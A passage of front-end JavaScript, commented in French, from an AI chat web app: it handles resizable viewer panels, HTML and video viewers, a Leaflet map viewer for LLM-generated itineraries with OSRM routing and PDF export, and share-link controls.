    const z = window.miaUiZoom ? window.miaUiZoom() : 1;
    const vw = window.innerWidth / z;
    const min = 360;
    const max = Math.max(min, Math.min(vw - 280, Math.round(vw * 0.85)));
    const w = Math.max(min, Math.min(Math.round(px), max));
    document.documentElement.style.setProperty('--viewer-width', w + 'px');
    return w;
}

// Poignées de redimensionnement au bord gauche des panneaux (drag). Désactivées < 768px (plein écran).
// La largeur (--viewer-width) est commune à tous les volets droits (HTML, carte…).
function initHtmlViewerResize() {
    const saved = parseInt(localStorage.getItem('htmlViewerWidth') || '', 10);
    if (saved) applyViewerWidth(saved);
    bindViewerResizeHandle(document.getElementById('htmlViewerResizer'));
    bindViewerResizeHandle(document.getElementById('mapViewerResizer'));
    bindViewerResizeHandle(document.getElementById('deckViewerResizer'));
    bindViewerResizeHandle(document.getElementById('tablesViewerResizer'));
}

function bindViewerResizeHandle(handle) {
    if (!handle) return;

    let resizing = false;
    handle.addEventListener('pointerdown', (e) => {
        if (window.innerWidth <= 768) return; // mobile = panneau plein écran, pas de resize
        resizing = true;
        handle.classList.add('dragging');
        document.body.style.userSelect = 'none';
        try { handle.setPointerCapture(e.pointerId); } catch (_) {}
        e.preventDefault();
    });
    handle.addEventListener('pointermove', (e) => {
        if (!resizing) return;
        // Position du pointeur en pixels d'écran → largeur en pixels de page.
        applyViewerWidth((window.innerWidth - e.clientX) / (window.miaUiZoom ? window.miaUiZoom() : 1));
    });
    const end = (e) => {
        if (!resizing) return;
        resizing = false;
        handle.classList.remove('dragging');
        document.body.style.userSelect = '';
        try { handle.releasePointerCapture(e.pointerId); } catch (_) {}
        const w = parseInt(getComputedStyle(document.documentElement).getPropertyValue('--viewer-width'), 10);
        if (w) localStorage.setItem('htmlViewerWidth', String(w));
        if (leafletMap) leafletMap.invalidateSize(); // la carte suit la nouvelle largeur
    };
    handle.addEventListener('pointerup', end);
    handle.addEventListener('pointercancel', end);
    handle.addEventListener('dblclick', () => { // double-clic = reset largeur par défaut
        document.documentElement.style.removeProperty('--viewer-width');
        localStorage.removeItem('htmlViewerWidth');
    });
}

function downloadHtml(html, filename) {
    const blob = new Blob([html], { type: 'text/html' });
    if (window.NativeBridge?.saveAndShare) {
        window.NativeBridge.saveAndShare(blob, filename || 'page.html');
        return;
    }
    const a    = document.createElement('a');
    const url  = URL.createObjectURL(blob);
    a.href     = url;
    a.download = filename || 'page.html';
    a.style.display = 'none';
    document.body.appendChild(a);
    a.click();
    a.remove();
    setTimeout(() => URL.revokeObjectURL(url), 8000);
}

function openHtmlInExternalWindow(html) {
    if (!html) return;
    // Réécriture des images générées (cf. absolutizeGeneratedAssets) : sans elle, dans un
    // document chargé via blob: les chemins /assets/img/generated/… se résolvent contre
    // l'URL blob: → images cassées (bug « agrandir » / ouvrir dans un nouvel onglet).
    const doc  = absolutizeGeneratedAssets(cleanHtmlCode(String(html)));
    const blob = new Blob([doc], { type: 'text/html' });
    // App mobile : window.open(blob:) n'est pas fiable en WebView → partage
    // natif du fichier HTML (le viewer interne reste le chemin principal).
    if (window.NativeBridge?.saveAndShare) {
        window.NativeBridge.saveAndShare(blob, 'page.html');
        return;
    }
    const url  = URL.createObjectURL(blob);
    const win  = window.open(url, '_blank', 'noopener,noreferrer');
    if (win) win.opener = null;
    setTimeout(() => URL.revokeObjectURL(url), 8000);
}

function openVideoViewer(videoUrl, msgId, loading, metaText, filename) {
    const viewer = document.getElementById('videoViewer');
    if (!viewer) return;
    if (!loading && !videoUrl) return;
    closeHtmlViewer();
    closeMapViewer();
    closeDeckViewer();
    closeTablesViewer();
    viewer.classList.add('open');
    setViewerLayoutState();

    const loadingEl = document.getElementById('videoViewerLoading');
    const contentEl = document.getElementById('videoViewerContent');
    const player    = document.getElementById('videoViewerPlayer');
    const metaEl    = document.getElementById('videoViewerMeta');

    if (loadingEl) loadingEl.style.display = loading ? '' : 'none';
    if (contentEl) contentEl.style.display = loading ? 'none' : '';

    if (loading) {
        currentVideoUrl = '';
        currentVideoMsgId = null;
        currentVideoMeta = null;
        currentVideoFilename = 'video.mp4';
        if (player) {
            player.pause();
            player.removeAttribute('src');
            player.load();
        }
    } else if (player && videoUrl) {
        currentVideoUrl   = videoUrl;
        currentVideoMsgId = msgId || null;
        currentVideoMeta  = metaText || null;
        currentVideoFilename = filename || 'video.mp4';
        player.src = videoUrl;
        player.load();
    }
    if (metaEl) metaEl.textContent = metaText || '';
}

function closeVideoViewer() {
    document.getElementById('videoViewer')?.classList.remove('open');
    const player = document.getElementById('videoViewerPlayer');
    if (player) {
        player.pause();
        player.removeAttribute('src');
        player.load();
    }
    currentVideoFilename = 'video.mp4';
    setViewerLayoutState();
}

function downloadVideoFromUrl(videoUrl, filename) {
    if (!videoUrl) return;
    // App mobile : téléchargement même-origine puis feuille de partage native.
    if (window.NativeBridge?.saveAndShare) {
        fetch(videoUrl)
            .then(r => { if (!r.ok) throw new Error('HTTP ' + r.status); return r.blob(); })
            .then(blob => window.NativeBridge.saveAndShare(blob, filename || 'video.mp4'))
            .catch(() => alert(t('Téléchargement de la vidéo impossible.')));
        return;
    }
    const a = document.createElement('a');
    a.href = videoUrl;
    a.download = filename || 'video.mp4';
    a.click();
}

let viewersControlsBound = false;
let richCardsDelegationBound = false;

// =========================================================
// VIEWER CARTE / ITINÉRAIRE (Leaflet + OpenStreetMap)
// =========================================================
// La spec d'itinéraire (JSON produit par le LLM, géocodé côté serveur) est
// rendue sur une carte Leaflet dans le volet droit : marqueurs numérotés,
// tracé OSRM par la route (fallback lignes droites), notes du trajet,
// export PDF (carte + notes, via l'export PDF serveur) et ouverture dans Google Maps.
let currentMapSpec      = null;
let currentMapMsgId     = null;
let currentMapMeta      = null;   // distance/durée OSRM du dernier rendu (pour l'export PDF)
let currentMapWarnings  = [];     // avertissements du dernier rendu (pour l'export PDF)
let leafletMap      = null;   // instance L.map (détruite à la fermeture du volet)
let mapScreenshoter = null;
let mapRenderSeq    = 0;      // anti-course : seul le rendu le plus récent aboutit

const MAP_PROFILE_LABELS = { driving: t('En voiture'), cycling: t('À vélo'), walking: t('À pied') };

function mapProfileToOsrm(profile) {
    return { driving: 'driving', cycling: 'cycling', walking: 'walking' }[profile] || 'driving';
}

// Instances OSRM publiques FOSSGIS (celles d'openstreetmap.org) : une instance
// PAR PROFIL. Indispensable : le serveur démo router.project-osrm.org ne sert
// que le profil voiture (le segment /walking/ y est ignoré) → un trajet à pied
// y suivait les routes avec des durées automobile. routed-foot suit les
// sentiers et chemins piétons, routed-bike les axes cyclables.
// NB : share.js réplique cette résolution — à synchroniser.
function mapOsrmBase(profile) {
    return {
        driving: 'https://routing.openstreetmap.de/routed-car',
        cycling: 'https://routing.openstreetmap.de/routed-bike',
        walking: 'https://routing.openstreetmap.de/routed-foot',
    }[profile] || 'https://routing.openstreetmap.de/routed-car';
}

function mapProfileToGmaps(profile) {
    return { driving: 'driving', cycling: 'bicycling', walking: 'walking' }[profile] || 'driving';
}

function mapAccentColor() {
    const c = getComputedStyle(document.documentElement).getPropertyValue('--accent').trim();
    return c || '#2563eb';
}

function setMapLoadingText(text) {
    const el = document.getElementById('mapViewerLoadingText');
    if (el) el.textContent = text;
}

function openMapViewer(spec, msgId, loading) {
    const viewer = document.getElementById('mapViewer');
    if (!viewer) return;
    closeHtmlViewer();
    closeVideoViewer();
    closeDeckViewer();
    closeTablesViewer();
    viewer.classList.add('open');
    setViewerLayoutState();

    document.getElementById('mapViewerLoading').style.display = loading ? '' : 'none';
    document.getElementById('mapViewerBody').style.display    = loading ? 'none' : '';
    if (loading) {
        setMapLoadingText(t('Calcul de l\'itinéraire…'));
        document.getElementById('mapViewerTitle').textContent = t('Itinéraire');
    }

    if (!loading && spec) renderMapSpec(spec, msgId);
}

function closeMapViewer() {
    document.getElementById('mapViewer')?.classList.remove('open');
    // Carte détruite à la fermeture : évite les instances fantômes et les
    // soucis de dimensions Leaflet quand le volet est masqué.
    if (leafletMap) {
        try { leafletMap.remove(); } catch (_) {}
        leafletMap = null;
        mapScreenshoter = null;
    }
    setViewerLayoutState();
}

// NB : la page de partage (share.js) réplique ce rendu en version épurée — à synchroniser.
async function renderMapSpec(spec, msgId) {
    if (!spec || !Array.isArray(spec.waypoints)) return;
    if (typeof L === 'undefined') {
        console.error('[Map] Leaflet indisponible');
        return;
    }
    currentMapSpec  = spec;
    currentMapMsgId = msgId || null;
    const seq = ++mapRenderSeq;

    document.getElementById('mapViewerLoading').style.display = 'none';
    document.getElementById('mapViewerBody').style.display    = '';
    document.getElementById('mapViewerTitle').textContent = spec.title || t('Itinéraire');

    // (Re)création de la carte — preferCanvas + tuiles CORS = export PNG possible
    if (leafletMap) {
        try { leafletMap.remove(); } catch (_) {}
        leafletMap = null;
        mapScreenshoter = null;
    }
    leafletMap = L.map('mapCanvas', { preferCanvas: true });
    L.tileLayer('https://tile.openstreetmap.org/{z}/{x}/{y}.png', {
        maxZoom: 19,
        crossOrigin: 'anonymous',
        attribution: '&copy; <a href="https://www.openstreetmap.org/copyright" target="_blank" rel="noopener">OpenStreetMap</a>',
    }).addTo(leafletMap);
    if (typeof L.simpleMapScreenshoter === 'function') {
        mapScreenshoter = L.simpleMapScreenshoter({ hidden: true, preventDownload: true }).addTo(leafletMap);
    }

    const waypoints = spec.waypoints;
    const located = waypoints.filter(w => typeof w.lat === 'number' && typeof w.lon === 'number');
    const lost    = waypoints.filter(w => typeof w.lat !== 'number' || typeof w.lon !== 'number');
    const warnings = [];
    if (lost.length) {
        warnings.push(t('Étape(s) non localisée(s) : ') + lost.map(w => w.name || w.query || '?').join(', ') + '.');
    }

    // Marqueurs numérotés (numéro = position dans le trajet complet)
    located.forEach(w => {
        const idx  = waypoints.indexOf(w) + 1;
        const icon = L.divIcon({
            className: 'map-marker-wrap',
            html: `<div class="map-marker">${idx}</div>`,
            iconSize: [30, 30], iconAnchor: [15, 30], popupAnchor: [0, -30],
        });
        const note = w.note ? `<div class="map-popup-note">${escHtml(w.note)}</div>` : '';
        L.marker([w.lat, w.lon], { icon, title: w.name || '' })
            .addTo(leafletMap)
            .bindPopup(`<strong>${idx}. ${escHtml(w.name || '')}</strong>${note}`);
    });

    if (located.length === 0) {
        leafletMap.setView([46.6, 2.4], 5); // vue France par défaut
        warnings.push(t('Aucune étape localisable — vérifiez les lieux demandés.'));
        renderMapNotes(spec, null, warnings);
        return;
    }

    leafletMap.fitBounds(L.latLngBounds(located.map(w => [w.lat, w.lon])), { padding: [40, 40], maxZoom: 14 });
    // Le volet vient de s'ouvrir : Leaflet doit recalculer ses dimensions
    setTimeout(() => { if (leafletMap && seq === mapRenderSeq) leafletMap.invalidateSize(); }, 80);

    renderMapNotes(spec, null, warnings); // stats affichées quand OSRM répond

    // Tracé réel par la route (OSRM public), fallback lignes droites pointillées
    let meta = null;
    let routeLatLngs = null;
    if (located.length >= 2) {
        try {
            const coords = located.map(w => `${w.lon},${w.lat}`).join(';');
            const ctrl = new AbortController();
            const timer = setTimeout(() => ctrl.abort(), 12000);
            const res = await fetch(
                `${mapOsrmBase(spec.profile)}/route/v1/${mapProfileToOsrm(spec.profile)}/${coords}?overview=full&geometries=geojson&steps=false`,
                { signal: ctrl.signal }
            );
            clearTimeout(timer);
            const data = await res.json();
            if (data && data.code === 'Ok' && data.routes && data.routes[0]) {
                routeLatLngs = data.routes[0].geometry.coordinates.map(c => [c[1], c[0]]);
                meta = { distance: data.routes[0].distance, duration: data.routes[0].duration, approx: false };
            }
        } catch (_) { /* OSRM injoignable → fallback ci-dessous */ }
    }
    if (seq !== mapRenderSeq || !leafletMap) return; // un rendu plus récent a pris la main

    if (routeLatLngs) {
        L.polyline(routeLatLngs, { color: mapAccentColor(), weight: 5, opacity: 0.85 }).addTo(leafletMap);
        leafletMap.fitBounds(L.latLngBounds(routeLatLngs), { padding: [40, 40] });
    } else if (located.length >= 2) {
        L.polyline(located.map(w => [w.lat, w.lon]), {
            color: mapAccentColor(), weight: 4, opacity: 0.7, dashArray: '8 8',
        }).addTo(leafletMap);
        warnings.push(t('Tracé approximatif : le calcul d\'itinéraire par la route est momentanément indisponible.'));
        meta = { approx: true };
    }
    renderMapNotes(spec, meta, warnings);
}

function formatMapDistance(meters) {
    if (!(meters > 0)) return '';
    return meters < 1000 ? `${Math.round(meters)} m` : `${(meters / 1000).toFixed(meters >= 100000 ? 0 : 1)} km`;
}

function formatMapDuration(seconds) {
    if (!(seconds > 0)) return '';
    const h = Math.floor(seconds / 3600);
    const m = Math.round((seconds % 3600) / 60);
    return h > 0
        ? t('{h} h {m}', { h: h, m: String(m).padStart(2, '0') })
        : t('{m} min', { m: m });
}

function buildMapStatParts(spec, meta) {
    const statParts = [MAP_PROFILE_LABELS[spec.profile] || MAP_PROFILE_LABELS.driving];
    if (meta && !meta.approx) {
        const d = formatMapDistance(meta.distance);
        if (d) statParts.push(d);
        // À pied, la durée OSRM ignore le dénivelé : l'estimation du modèle
        // (duration_hint, qui en tient compte) prime ; sinon la durée à plat
        // est affichée avec sa réserve. Autres profils : durée OSRM.
        const duree = formatMapDuration(meta.duration);
        if (spec.profile === 'walking' && spec.duration_hint) {
            statParts.push(spec.duration_hint);
        } else if (spec.profile === 'walking' && duree) {
            statParts.push(window.t('≈ {duree} (hors dénivelé)', { duree: duree }));
        } else if (duree) {
            statParts.push(`≈ ${duree}`);
        }
    } else if (spec.duration_hint) {
        statParts.push(spec.duration_hint);
    }
    return statParts;
}

function renderMapNotes(spec, meta, warnings) {
    // Mémorisés pour l'export PDF (mêmes données que le panneau de notes)
    currentMapMeta     = meta || null;
    currentMapWarnings = (warnings || []).filter(Boolean);

    const titleEl    = document.getElementById('mapNotesTitle');
    const statsEl    = document.getElementById('mapNotesStats');
    const summaryEl  = document.getElementById('mapNotesSummary');
    const stepsEl    = document.getElementById('mapNotesSteps');
    const generalEl  = document.getElementById('mapNotesGeneral');
    const warnEl     = document.getElementById('mapNotesWarnings');
    if (!titleEl) return;

    titleEl.textContent = spec.title || t('Itinéraire');
    statsEl.textContent = buildMapStatParts(spec, meta).join(' · ');

    summaryEl.textContent = spec.summary || '';
    summaryEl.style.display = spec.summary ? '' : 'none';

    stepsEl.innerHTML = (spec.waypoints || []).map(w => {
        const lostBadge = (typeof w.lat !== 'number' || typeof w.lon !== 'number')
            ? ' <span class="map-step-lost" title="Lieu non localisé sur la carte">non localisée</span>' : '';
        const note = w.note ? `<span class="map-step-note">${escHtml(w.note)}</span>` : '';
        return `<li><strong>${escHtml(w.name || w.query || '?')}</strong>${lostBadge}${note}</li>`;
    }).join('');

    const notes = Array.isArray(spec.notes) ? spec.notes.filter(Boolean) : [];
    generalEl.innerHTML = notes.map(n => `<li>${escHtml(n)}</li>`).join('');
    generalEl.style.display = notes.length ? '' : 'none';

    const warns = (warnings || []).filter(Boolean);
    warnEl.innerHTML = warns.map(w => `<div>⚠ ${escHtml(w)}</div>`).join('');
    warnEl.style.display = warns.length ? '' : 'none';
}

function mapExportFilename(ext) {
    const titre = (currentMapSpec && currentMapSpec.title) || 'itineraire';
    const slug = titre.toLowerCase().normalize('NFD').replace(/[̀-ͯ]/g, '')
        .replace(/[^a-z0-9]+/g, '-').replace(/(^-|-$)/g, '') || 'itineraire';
    return slug + '.' + (ext || 'pdf');
}

// Capture PNG du screenshoter → data-URI JPEG compressé (fond blanc, largeur
// bornée) : reste largement sous la limite serveur de l'export PDF.
async function mapScreenshotToJpegDataUri(blob) {
    const url = URL.createObjectURL(blob);
    try {
        const img = await new Promise((resolve, reject) => {
            const i = new Image();
            i.onload  = () => resolve(i);
            i.onerror = () => reject(new Error('screenshot illisible'));
            i.src = url;
        });
        const MAX_W  = 1600;
        const scale  = Math.min(1, MAX_W / (img.naturalWidth || MAX_W));
        const canvas = document.createElement('canvas');
        canvas.width  = Math.max(1, Math.round(img.naturalWidth * scale));
        canvas.height = Math.max(1, Math.round(img.naturalHeight * scale));
        const ctx = canvas.getContext('2d');
        ctx.fillStyle = '#ffffff';
        ctx.fillRect(0, 0, canvas.width, canvas.height);
        ctx.drawImage(img, 0, 0, canvas.width, canvas.height);
        return canvas.toDataURL('image/jpeg', 0.85);
    } finally {
        URL.revokeObjectURL(url);
    }
}

// Document imprimable : carte + notes du trajet (mêmes données que le panneau
// de notes). Styles inline simples, compatibles Dompdf.
function buildMapPdfHtml(imgDataUri) {
    const spec  = currentMapSpec || {};
    const stats = buildMapStatParts(spec, currentMapMeta).join(' · ');
    const steps = (spec.waypoints || []).map(w => {
        const lost = (typeof w.lat !== 'number' || typeof w.lon !== 'number')
            ? ' <em style="color:#a15c00">(non localisée sur la carte)</em>' : '';
        const note = w.note ? ` — ${escHtml(w.note)}` : '';
        return `<li style="margin:3px 0"><strong>${escHtml(w.name || w.query || '?')}</strong>${lost}${note}</li>`;
    }).join('');
    const notes = (Array.isArray(spec.notes) ? spec.notes.filter(Boolean) : [])
        .map(n => `<li style="margin:3px 0">${escHtml(n)}</li>`).join('');
    const warns = currentMapWarnings
        .map(w => `<div style="color:#a15c00;margin:3px 0">⚠ ${escHtml(w)}</div>`).join('');

    return `<div style="color:#111">
<h1 style="font-size:17pt;margin:0 0 4px">${escHtml(spec.title || t('Itinéraire'))}</h1>
<div style="color:#555;font-size:10pt;margin:0 0 10px">${escHtml(stats)}</div>
<img src="${imgDataUri}" style="width:100%;border:1px solid #ddd" alt="Carte de l'itinéraire">
${spec.summary ? `<p style="margin:10px 0 0">${escHtml(spec.summary)}</p>` : ''}
${steps ? `<h2 style="font-size:13pt;margin:14px 0 4px">Étapes</h2><ol style="margin:0;padding-left:22px">${steps}</ol>` : ''}
${notes ? `<h2 style="font-size:13pt;margin:14px 0 4px">Notes</h2><ul style="margin:0;padding-left:22px">${notes}</ul>` : ''}
${warns ? `<div style="margin-top:12px">${warns}</div>` : ''}
</div>`;
}

// Téléchargement PNG brut : filet quand le message n'est pas (encore) persisté.
function downloadMapScreenshot(blob) {
    const a   = document.createElement('a');
    const url = URL.createObjectURL(blob);
    a.href = url;
    a.download = mapExportFilename('png');
    a.style.display = 'none';
    document.body.appendChild(a);
    a.click();
    a.remove();
    setTimeout(() => URL.revokeObjectURL(url), 8000);
}

async function exportMapPdf() {
    if (!leafletMap || !mapScreenshoter) return;
    const btn = document.getElementById('mapViewerPdf');
    if (btn) btn.disabled = true;
    try {
        leafletMap.closePopup();
        const blob = await mapScreenshoter.takeScreen('blob');

        if (!currentMapMsgId) {
            // Pas d'id de message → l'export PDF serveur est impossible : PNG de secours
            downloadMapScreenshot(blob);
            return;
        }

        const imgDataUri = await mapScreenshotToJpegDataUri(blob);
        const res = await fetchWithSessionGuard(`/chat/message/${encodeURIComponent(currentMapMsgId)}/pdf`, {
            method: 'POST',
            headers: {
                'X-CSRF-Token': csrfToken,
                'Content-Type': 'application/json',
                'Accept': 'application/pdf',
            },
            body: JSON.stringify({ html: buildMapPdfHtml(imgDataUri) }),
        });
        if (!res.ok) {
            const data = await res.json().catch(() => ({}));
            throw new Error(data.error || `HTTP ${res.status}`);
        }
        downloadBlobAsFile(await res.blob(), mapExportFilename('pdf'));
    } catch (e) {
        if (e instanceof Error && e.message === 'SESSION_EXPIRED') return;
        console.error('[Map] Export PDF impossible', e);
        alert(t('Export PDF impossible (tuiles de carte non chargées ?). Réessayez une fois la carte affichée.'));
    } finally {
        if (btn) btn.disabled = false;
    }
}

function openMapInGoogleMaps() {
    const spec = currentMapSpec;
    if (!spec) return;
    const pts = (spec.waypoints || []).filter(w => typeof w.lat === 'number' && typeof w.lon === 'number');
    if (pts.length < 2) return;
    const fmt = w => `${w.lat},${w.lon}`;
    // Google Maps accepte au plus 9 étapes intermédiaires dans une URL de direction
    let vias = pts.slice(1, -1);
    if (vias.length > 9) vias = vias.slice(0, 9);
    const params = new URLSearchParams({
        api: '1',
        origin: fmt(pts[0]),
        destination: fmt(pts[pts.length - 1]),
        travelmode: mapProfileToGmaps(spec.profile),
    });
    if (vias.length) params.set('waypoints', vias.map(fmt).join('|'));
    const win = window.open('https://www.google.com/maps/dir/?' + params.toString(), '_blank', 'noopener,noreferrer');
    if (win) win.opener = null;
}

async function generateMap(prompt, toolId) {
    if (!convId()) {
        if (!await createConversation()) return;
    }

    appendMessage('user', prompt);
    msgInput.value = '';
    msgInput.style.height = 'auto';
    sendBtn.disabled = true;
    clearFiles();

    // Ouvre le volet carte en mode chargement
    openMapViewer(null, null, true);

    // Placeholder dans le chat
    const assistantEl = appendMessage('assistant', '', [], true);
    const mdEl = assistantEl.querySelector('.md-render');
    if (mdEl) {
        mdEl.innerHTML = '<span style="color:var(--text-muted);font-style:italic;font-size:13px">🗺 Construction de l\'itinéraire en cours…</span>';
    }

    const fd = new FormData();
    fd.append('message', prompt);
    fd.append('tool_id', toolId);

    try {
        const response = await fetch(`/chat/${convId()}/generate-map`, {
            method: 'POST',
            headers: { 'X-CSRF-Token': csrfToken },
            body: fd,
        });

        if (!response.ok) {
            const errData = await response.json().catch(() => ({}));
            if (response.status === 429 && handleQuotaExceededPayload(errData)) {
                assistantEl.closest('.message')?.remove();
                closeMapViewer();
                return;
            }
            throw new Error(errData.error || t('Erreur serveur ({code})', { code: response.status }));
        }

        const reader  = response.body.getReader();
        const decoder = new TextDecoder();
        let buffer    = '';
        let rawSpec   = '';
        let gotError  = false;

        while (true) {
            const { done, value } = await reader.read();
            if (done) break;

            buffer += decoder.decode(value, { stream: true });
            const lines = buffer.split('\n');
            buffer = lines.pop();

            for (const line of lines) {
                if (!line.startsWith('data: ')) {
                    if (looksLikeAuthFailure(line)) {
                        try { reader.cancel(); } catch (_) {}
                        showSessionExpiredModal();
                        return;
                    }
                    continue;
                }
                let json;
                try { json = JSON.parse(line.slice(6)); }
                catch (_p) {
                    if (looksLikeAuthFailure(line)) {
                        try { reader.cancel(); } catch (_) {}
                        showSessionExpiredModal();
                        return;
                    }
                    continue;
                }
                if (json.error === 'session_expired' || json.authenticated === false) {
                    try { reader.cancel(); } catch (_) {}
                    showSessionExpiredModal(json.login_url || LOGIN_PATH);
                    return;
                }

                if (json.chunk) {
                    // Progression lisible : nombre d'étapes déjà rédigées par le LLM
                    rawSpec += json.chunk;
                    const steps = (rawSpec.match(/"name"/g) || []).length;
                    setMapLoadingText(steps > 0
                        ? tn(steps, 'Construction du trajet… {n} étape rédigée', 'Construction du trajet… {n} étapes rédigées')
                        : t('Construction du trajet…'));
                }

                if (json.map_progress && json.map_progress.phase === 'geocoding') {
                    setMapLoadingText(t('Localisation des étapes sur la carte…'));
                }

                if (json.llm_error) {
                    gotError = true;
                    renderInlineError(assistantEl, json.llm_error);
                }

                if (json.done) {
                    applyQuotaStatus(json.quota_status || null);
                    applyConversationCreditsTotal(json.conversation_credits_total || 0);
                    if (json.map_error || gotError || !json.map) {
                        closeMapViewer();
                        break;
                    }

                    // Bulle chat → carte compacte « Ouvrir la carte »
                    const body = assistantEl.closest('.msg-body') || assistantEl.parentElement;
                    if (body) {
                        const mdSpan = assistantEl.querySelector('.md-render');
                        if (mdSpan) mdSpan.innerHTML = '';
                        assistantEl.classList.remove('streaming');
                        assistantEl.insertAdjacentHTML('beforebegin', buildMapCard(json.msg_id, json.map));
                    }
                    scrollBottom();

                    // Rendu de la carte dans le volet droit
                    openMapViewer(json.map, json.msg_id || null, false);
                }
            }
        }
    } catch (err) {
        closeMapViewer();
        renderInlineError(assistantEl, {
            kind: 'generic',
            title: t('Génération impossible'),
            message: err && err.message ? err.message : t('L\'itinéraire n\'a pas pu être généré. Réessayez.'),
        });
    }

    sendBtn.disabled = msgInput.value.trim() === '' && pendingFiles.length === 0;
}

function bindViewerControls() {
    if (viewersControlsBound) return;
    viewersControlsBound = true;

    document.getElementById('htmlViewerClose')?.addEventListener('click', closeHtmlViewer);

    // ----- Viewer carte / itinéraire -----
    document.getElementById('mapViewerClose')?.addEventListener('click', closeMapViewer);
    document.getElementById('mapViewerPdf')?.addEventListener('click', exportMapPdf);
    document.getElementById('mapViewerGmaps')?.addEventListener('click', openMapInGoogleMaps);
    document.getElementById('mapViewerNotesToggle')?.addEventListener('click', function () {
        const notes = document.getElementById('mapNotes');
        if (!notes) return;
        notes.classList.toggle('collapsed');
        this.classList.toggle('edit-active', !notes.classList.contains('collapsed'));
        // La carte récupère la place libérée
        setTimeout(() => leafletMap && leafletMap.invalidateSize(), 60);
    });

    document.getElementById('htmlTabCode')?.addEventListener('click', function () {
        showHtmlViewerCode(currentHtmlContent);
    });

    document.getElementById('htmlTabPreview')?.addEventListener('click', function () {
        if (currentHtmlContent) switchToHtmlPreview(currentHtmlContent);
    });

    document.getElementById('htmlViewerDownload')?.addEventListener('click', async function () {
        // Télécharge la version autonome : images générées ré-embarquées en data-URI côté serveur.
        if (currentHtmlMsgId) {
            try {
                const res  = await fetch(`/chat/message/${currentHtmlMsgId}/html?inline=1`, { headers: { 'X-CSRF-Token': csrfToken } });
                const data = await res.json().catch(() => ({}));
                if (data && data.html) { downloadHtml(data.html, 'page.html'); return; }
            } catch (_) { /* repli sur le contenu en mémoire */ }
        }
        if (currentHtmlContent) downloadHtml(currentHtmlContent, 'page.html');
    });

    document.getElementById('htmlViewerNewTab')?.addEventListener('click', function () {
        if (!currentHtmlContent) return;
        openHtmlInExternalWindow(currentHtmlContent);
    });

    document.getElementById('htmlViewerRefresh')?.addEventListener('click', refreshHtmlPreview);
    document.getElementById('htmlDeviceDesktop')?.addEventListener('click', function () { setPreviewDevice('desktop'); });
    document.getElementById('htmlDeviceMobile')?.addEventListener('click', function () { setPreviewDevice('mobile'); });
    initHtmlViewerResize();

    // ----- Mode édition de l'aperçu HTML -----
    document.getElementById('htmlViewerEdit')?.addEventListener('click', function () {
        setHtmlEditMode(!htmlEditMode);
    });

    // Messages de l'éditeur injecté dans l'iframe (origine opaque → on filtre par source).
    window.addEventListener('message', function (e) {
        const frame = document.getElementById('htmlViewerFrame');
        if (!frame || e.source !== frame.contentWindow) return;
        const d = e.data || {};
        if (d.type === 'mia-html-changed' && typeof d.html === 'string') {
            saveEditedHtml(d.html);
        } else if (d.type === 'mia-request-image') {
            openHtmlImagePicker(d.mode);
        } else if (d.type === 'mia-editor-ready' && htmlEditMode) {
            // Rechargement de l'aperçu (Rafraîchir) pendant l'édition → resynchronise l'état.
            postToHtmlPreview({ type: 'mia-edit-mode', on: true });
        }
    });

    document.getElementById('htmlImagePickerFile')?.addEventListener('change', function () {
        const file = this.files && this.files[0];
        this.value = '';
        if (file) uploadHtmlPickedImage(file);
    });
    document.getElementById('htmlImagePickerInsert')?.addEventListener('click', function () {
        const url = (document.getElementById('htmlImagePickerUrl')?.value || '').trim();
        if (!url) return;
        if (!/^https?:\/\//i.test(url)) {
            showToast(t('URL d\'image invalide (http(s) attendu).'), 'error');
            return;
        }
        sendImageToHtmlPreview(url);
    });
    document.getElementById('htmlImagePickerUrl')?.addEventListener('keydown', function (e) {
        if (e.key === 'Enter') {
            e.preventDefault();
            document.getElementById('htmlImagePickerInsert')?.click();
        }
    });
    document.getElementById('htmlImagePickerCancel')?.addEventListener('click', closeHtmlImagePicker);

    document.getElementById('videoViewerClose')?.addEventListener('click', closeVideoViewer);

    document.getElementById('videoViewerDownload')?.addEventListener('click', function () {
        if (!currentVideoUrl) return;
        downloadVideoFromUrl(currentVideoUrl, currentVideoFilename || 'video.mp4');
    });

    document.getElementById('videoViewerNewTab')?.addEventListener('click', function () {
        if (!currentVideoUrl) return;
        window.open(currentVideoUrl, '_blank', 'noopener,noreferrer');
    });

    // Évite toute ouverture résiduelle (BFCache/navigation) au chargement.
    closeHtmlViewer();
    closeVideoViewer();
    closeMapViewer();
    closeDeckViewer();
    closeTablesViewer();
}

// Délégation pour les cartes HTML, vidéo et itinéraire dans le fil de messages
// =========================================================
// PARTAGE D'UNE CRÉATION PAR LIEN UNIQUE (/share/{token})
// =========================================================
// Le lien n'est visible que par les utilisateurs CONNECTÉS à l'app. Premier
// clic → création du lien + copie presse-papier ; bouton « Partagé » → petit
// menu Copier / Régénérer / Révoquer.

async function shareCreationRequest(msgId, regenerate) {
    const body = new FormData();
    if (regenerate) body.append('regenerate', '1');
    const res = await fetch(`/chat/message/${msgId}/share`, {
        method: 'POST',
        headers: { 'X-CSRF-Token': csrfToken, 'Accept': 'application/json' },
        body,
    });
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    return res.json();
}

async function unshareCreationRequest(msgId) {
    const res = await fetch(`/chat/message/${msgId}/unshare`, {
        method: 'POST',
        headers: { 'X-CSRF-Token': csrfToken, 'Accept': 'application/json' },
    });
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    return res.json();
}

// Synchronise tous les boutons Partager du message (carte + actions image-only).
function setShareButtonsState(msgId, token) {
    document.querySelectorAll(`.btn-share-creation[data-msg-id="${msgId}"]`).forEach((btn) => {
        btn.dataset.shareToken = token || '';
        btn.classList.toggle('shared', !!token);
        const svg = btn.querySelector('svg');
        btn.innerHTML = (svg ? svg.outerHTML : SHARE_CREATION_SVG) + (token ? t('Partagé') : t('Partager'));
    });
}

async function copyShareLink(token) {
    const url = `${location.origin}/share/${token}`;
    try {
        await navigator.clipboard.writeText(url);
        showToast(t('Lien copié — visible uniquement par les utilisateurs connectés.'), 'success');
    } catch (_err) {
        showToast(t('Copie impossible. Lien : {url}', { url: url }), 'error');
    }
}

function closeSharePopover() {
    document.getElementById('sharePopover')?.remove();
}

// Menu flottant du bouton « Partagé » : Copier / Régénérer / Révoquer.
function openSharePopover(btn) {
    closeSharePopover();
    const msgId = btn.dataset.msgId;
    const token = btn.dataset.shareToken || '';
    if (!msgId || !token) return;

    const pop = document.createElement('div');
    pop.id = 'sharePopover';
    pop.className = 'share-popover';
    pop.innerHTML = `
        <button type="button" data-share-action="copy">Copier le lien</button>
